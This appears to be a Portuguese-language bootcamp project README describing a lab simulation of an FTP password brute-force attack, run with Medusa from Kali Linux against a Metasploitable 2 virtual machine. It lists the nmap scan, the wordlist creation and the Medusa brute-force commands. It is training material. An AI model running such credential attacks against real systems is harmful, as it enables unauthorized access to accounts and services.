# BootcampCibersegurancaProjetoDIO_1
Entrega de projeto para conclusão do Módulo: Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Nesta simulação foram realizados testes de Brute Force no Kali Linux a partir da utilização do Medusa. Outros tipos de ataques foram estudados como Ataque de Dicionário, Ataque de Permultação, Ataque Híbrido, Password Spraying e Credential Stuffing. Também outras ferramentas além do Medusa como Hydra, Ncrack, John the ripper, Wpscan e Patator.

O ataque com Medusa foi simulado dentro de uma VM com instalação do Kali Linux, em ataque a uma segunda VM contendo Sistema Operacional Metasploitable 2, onde foi criado um Snapshot para salvar as suas configurações iniciais caso algum dos testes realizados afetasse a sua configuração.

1. Inicialmente, na VM com Metasploitable 2 foi utilizado o comando a seguir para identificar o seu IP:
     <IP A>

2. Posteriormente, na VM com Kali Linux:
2.2. Para identificar se as VM estão na mesma rede:
     <Ping -c 3 +IPmetasploitable2>

2.3. Para identificar os serviços e as versões que ele está rodando em cada uma destas portas:
     <Nmap -sV -p 21,22,80,445,139 +IPmetasploitable2>

2.4. Para tentar acessar o FTP da Metasploitable2 (no entanto ainda não foi possível):
     <FTP +IPmetasploitable2>

2.5. Para criar wordlists de login e senha para testes de Força Bruta:
     <echo -e "user\nmsfadmin\nadmin\nroot" > users.txt>
     <echo -e "123456\password\nqwerty\nmsfadmin" > pass.txt>

2.6. Para realizar combinações de logins e senhas criados nos comandos acima:
     <Medusa -h +IPmetasploitable2 -U users.txt -P pass.txt -M ftp -t 6>

2.7. Com o login e senhas descobertos no comando anterior, foi possível acessar a VM do Metasploitable2 a partir do comando:
     <FTP +IPmetasploitable2>

